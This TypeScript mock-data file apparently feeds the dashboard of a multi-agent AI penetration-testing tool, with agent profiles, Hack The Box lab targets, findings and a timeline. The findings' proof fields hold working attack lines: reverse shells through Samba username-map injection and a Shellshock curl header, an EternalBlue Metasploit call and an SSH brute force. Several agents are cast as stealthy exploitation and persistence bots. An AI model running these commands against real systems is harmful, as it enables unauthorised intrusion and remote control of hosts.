export interface Agent {
  id: string;
  name: string;
  codename: string;
  role: "Recon" | "Exploitation" | "PrivEsc" | "Persistence" | "Reporting";
  status: "idle" | "scanning" | "exploiting" | "escalating" | "reporting";
  avatar: string;
  skills: {
    reconnaissance: number;
    exploitation: number;
    privilegeEscalation: number;
    lateralMovement: number;
    persistence: number;
    reporting: number;
  };
  tools: string[];
  behavior: {
    style: "stealthy" | "noisy";
    autonomy: boolean;
    aggressiveness: number;
  };
  systemPrompt: string;
  constraints: string[];
  performance: {
    successRate: number;
    speed: number;
    detectionRate: number;
    engagements: number;
  };
}

export interface Target {
  id: string;
  ip: string;
  hostname: string;
  os: string;
  tags: string[];
  status: "in-scope" | "out-of-scope";
  phase: "recon" | "enumeration" | "exploitation" | "post-exploitation" | "complete";
  risk: number;
  assignedAgents: string[];
  ports: { port: number; service: string; state: string }[];
}

export interface Finding {
  id: string;
  title: string;
  severity: "critical" | "high" | "medium" | "low" | "info";
  cve: string;
  target: string;
  agent: string;
  timestamp: string;
  description: string;
  proof: string;
  mitre: string;
}

export interface TimelineEvent {
  id: string;
  timestamp: string;
  agent: string;
  action: string;
  target: string;
  type: "info" | "success" | "warning" | "error";
}

/** Attack path graph edge metadata (from API ``/api/attack-steps``). */
export interface AttackStep {
  id: string;
  from: string;
  to: string;
  technique: string;
  finding?: string;
  severity: "critical" | "high" | "medium" | "low" | "info";
}

export interface CollabTask {
  id: string;
  title: string;
  assignedTo: string;
  status: "pending" | "in-progress" | "done";
}

export interface CollabNote {
  id: string;
  agent: string;
  content: string;
  timestamp: string;
}

export const mockAgents: Agent[] = [
  {
    id: "a1",
    name: "Shadow Scanner",
    codename: "WRAITH",
    role: "Recon",
    status: "scanning",
    avatar: "👻",
    skills: { reconnaissance: 5, exploitation: 2, privilegeEscalation: 1, lateralMovement: 2, persistence: 1, reporting: 3 },
    tools: ["nmap", "masscan", "amass", "subfinder", "nuclei"],
    behavior: { style: "stealthy", autonomy: true, aggressiveness: 2 },
    systemPrompt: "You are a stealthy reconnaissance agent...",
    constraints: ["Do not scan out-of-scope targets", "Rate limit: 100 req/s"],
    performance: { successRate: 94, speed: 87, detectionRate: 8, engagements: 47 },
  },
  {
    id: "a2",
    name: "Payload Dropper",
    codename: "VENOM",
    role: "Exploitation",
    status: "exploiting",
    avatar: "🐍",
    skills: { reconnaissance: 2, exploitation: 5, privilegeEscalation: 4, lateralMovement: 3, persistence: 3, reporting: 1 },
    tools: ["metasploit", "burpsuite", "sqlmap", "gobuster", "custom-exploits"],
    behavior: { style: "noisy", autonomy: false, aggressiveness: 4 },
    systemPrompt: "You are an aggressive exploitation agent...",
    constraints: ["Require human approval for RCE", "No DoS attacks"],
    performance: { successRate: 78, speed: 65, detectionRate: 45, engagements: 32 },
  },
  {
    id: "a3",
    name: "Root Climber",
    codename: "APEX",
    role: "PrivEsc",
    status: "escalating",
    avatar: "🦅",
    skills: { reconnaissance: 3, exploitation: 3, privilegeEscalation: 5, lateralMovement: 4, persistence: 4, reporting: 2 },
    tools: ["linpeas", "winpeas", "bloodhound", "mimikatz", "rubeus"],
    behavior: { style: "stealthy", autonomy: true, aggressiveness: 3 },
    systemPrompt: "You are a privilege escalation specialist...",
    constraints: ["No kernel exploits without approval"],
    performance: { successRate: 82, speed: 72, detectionRate: 22, engagements: 28 },
  },
  {
    id: "a4",
    name: "Ghost Writer",
    codename: "SCRIBE",
    role: "Reporting",
    status: "idle",
    avatar: "📝",
    skills: { reconnaissance: 1, exploitation: 1, privilegeEscalation: 1, lateralMovement: 1, persistence: 1, reporting: 5 },
    tools: ["markdown", "latex", "screenshot-tool"],
    behavior: { style: "stealthy", autonomy: true, aggressiveness: 1 },
    systemPrompt: "You are a report generation agent...",
    constraints: ["Follow OSCP report format"],
    performance: { successRate: 98, speed: 90, detectionRate: 0, engagements: 50 },
  },
  {
    id: "a5",
    name: "Net Crawler",
    codename: "SPIDER",
    role: "Persistence",
    status: "scanning",
    avatar: "🕷️",
    skills: { reconnaissance: 3, exploitation: 2, privilegeEscalation: 2, lateralMovement: 5, persistence: 5, reporting: 2 },
    tools: ["empire", "cobalt-strike", "sliver", "ssh-tunnels"],
    behavior: { style: "stealthy", autonomy: true, aggressiveness: 2 },
    systemPrompt: "You are a persistence and lateral movement specialist...",
    constraints: ["Maintain stealth at all costs"],
    performance: { successRate: 88, speed: 55, detectionRate: 12, engagements: 21 },
  },
];

export const mockTargets: Target[] = [
  {
    id: "t1", ip: "10.10.10.40", hostname: "blue.htb", os: "Windows 7 SP1",
    tags: ["smb", "eternal-blue", "internal"], status: "in-scope",
    phase: "exploitation", risk: 92, assignedAgents: ["a1", "a2"],
    ports: [
      { port: 135, service: "msrpc", state: "open" },
      { port: 139, service: "netbios-ssn", state: "open" },
      { port: 445, service: "microsoft-ds", state: "open" },
    ],
  },
  {
    id: "t2", ip: "10.10.10.3", hostname: "lame.htb", os: "Linux 2.6",
    tags: ["smb", "distcc", "internal"], status: "in-scope",
    phase: "post-exploitation", risk: 78, assignedAgents: ["a1", "a3"],
    ports: [
      { port: 21, service: "ftp", state: "open" },
      { port: 22, service: "ssh", state: "open" },
      { port: 139, service: "netbios-ssn", state: "open" },
      { port: 445, service: "microsoft-ds", state: "open" },
      { port: 3632, service: "distcc", state: "open" },
    ],
  },
  {
    id: "t3", ip: "10.10.10.56", hostname: "shocker.htb", os: "Linux Ubuntu",
    tags: ["web", "shellshock", "external"], status: "in-scope",
    phase: "enumeration", risk: 65, assignedAgents: ["a1"],
    ports: [
      { port: 80, service: "http", state: "open" },
      { port: 2222, service: "ssh", state: "open" },
    ],
  },
  {
    id: "t4", ip: "10.10.10.14", hostname: "grandpa.htb", os: "Windows Server 2003",
    tags: ["web", "iis", "internal"], status: "in-scope",
    phase: "recon", risk: 55, assignedAgents: [],
    ports: [{ port: 80, service: "http", state: "open" }],
  },
  {
    id: "t5", ip: "192.168.1.1", hostname: "router.local", os: "Unknown",
    tags: ["network", "infrastructure"], status: "out-of-scope",
    phase: "recon", risk: 0, assignedAgents: [],
    ports: [],
  },
];

export const mockFindings: Finding[] = [
  {
    id: "f1", title: "MS17-010 EternalBlue RCE", severity: "critical",
    cve: "CVE-2017-0144", target: "10.10.10.40", agent: "VENOM",
    timestamp: "2024-01-15T14:32:00Z",
    description: "Remote code execution via SMBv1",
    proof: "msfconsole > use exploit/windows/smb/ms17_010_eternalblue\n[+] SYSTEM shell obtained",
    mitre: "T1210 - Exploitation of Remote Services",
  },
  {
    id: "f2", title: "Samba 3.0.20 Command Injection", severity: "critical",
    cve: "CVE-2007-2447", target: "10.10.10.3", agent: "VENOM",
    timestamp: "2024-01-15T13:15:00Z",
    description: "Username map script command injection in Samba",
    proof: "smbclient //10.10.10.3/tmp -U './=`nohup nc -e /bin/sh 10.10.14.5 4444`'",
    mitre: "T1059 - Command and Scripting Interpreter",
  },
  {
    id: "f3", title: "Shellshock CGI RCE", severity: "high",
    cve: "CVE-2014-6271", target: "10.10.10.56", agent: "WRAITH",
    timestamp: "2024-01-15T12:45:00Z",
    description: "Bash environment variable injection via CGI",
    proof: "curl -H \"User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/10.10.14.5/4444 0>&1\"",
    mitre: "T1190 - Exploit Public-Facing Application",
  },
  {
    id: "f4", title: "Weak SSH Credentials", severity: "medium",
    cve: "N/A", target: "10.10.10.3", agent: "WRAITH",
    timestamp: "2024-01-15T11:20:00Z",
    description: "Default credentials found: user:user",
    proof: "hydra -l user -P rockyou.txt ssh://10.10.10.3\n[22][ssh] host: 10.10.10.3 login: user password: user",
    mitre: "T1078 - Valid Accounts",
  },
  {
    id: "f5", title: "Anonymous FTP Access", severity: "low",
    cve: "N/A", target: "10.10.10.3", agent: "WRAITH",
    timestamp: "2024-01-15T10:55:00Z",
    description: "FTP allows anonymous login",
    proof: "ftp 10.10.10.3\nName: anonymous\n230 Login successful.",
    mitre: "T1078.001 - Default Accounts",
  },
];

export const mockTimeline: TimelineEvent[] = [
  { id: "e1", timestamp: "14:32:15", agent: "VENOM", action: "Obtained SYSTEM shell on blue.htb", target: "10.10.10.40", type: "success" },
  { id: "e2", timestamp: "14:30:02", agent: "VENOM", action: "Launching MS17-010 exploit", target: "10.10.10.40", type: "warning" },
  { id: "e3", timestamp: "14:28:45", agent: "WRAITH", action: "Port scan complete - 3 open ports", target: "10.10.10.40", type: "info" },
  { id: "e4", timestamp: "14:25:10", agent: "APEX", action: "Escalated to root via SUID binary", target: "10.10.10.3", type: "success" },
  { id: "e5", timestamp: "14:22:33", agent: "APEX", action: "Running LinPEAS enumeration", target: "10.10.10.3", type: "info" },
  { id: "e6", timestamp: "14:18:00", agent: "WRAITH", action: "Discovered shellshock in /cgi-bin/user.sh", target: "10.10.10.56", type: "warning" },
  { id: "e7", timestamp: "14:15:22", agent: "SPIDER", action: "Establishing SSH tunnel persistence", target: "10.10.10.3", type: "info" },
  { id: "e8", timestamp: "14:10:05", agent: "WRAITH", action: "Starting enumeration on shocker.htb", target: "10.10.10.56", type: "info" },
  { id: "e9", timestamp: "14:05:00", agent: "SCRIBE", action: "Generated interim report for lame.htb", target: "10.10.10.3", type: "success" },
  { id: "e10", timestamp: "14:00:00", agent: "WRAITH", action: "Engagement ALPHA-7 initiated", target: "ALL", type: "info" },
];

export const phaseColors: Record<string, string> = {
  recon: "neon-cyan",
  enumeration: "neon-amber",
  exploitation: "neon-red",
  "post-exploitation": "neon-purple",
  complete: "neon-green",
};

export const severityColors: Record<string, string> = {
  critical: "text-neon-red",
  high: "text-neon-amber",
  medium: "text-neon-amber",
  low: "text-neon-green",
  info: "text-neon-cyan",
};

export const statusConfig: Record<string, { color: string; label: string }> = {
  idle: { color: "bg-muted-foreground", label: "IDLE" },
  scanning: { color: "bg-neon-cyan", label: "SCANNING" },
  exploiting: { color: "bg-neon-red", label: "EXPLOITING" },
  escalating: { color: "bg-neon-amber", label: "ESCALATING" },
  reporting: { color: "bg-neon-green", label: "REPORTING" },
};
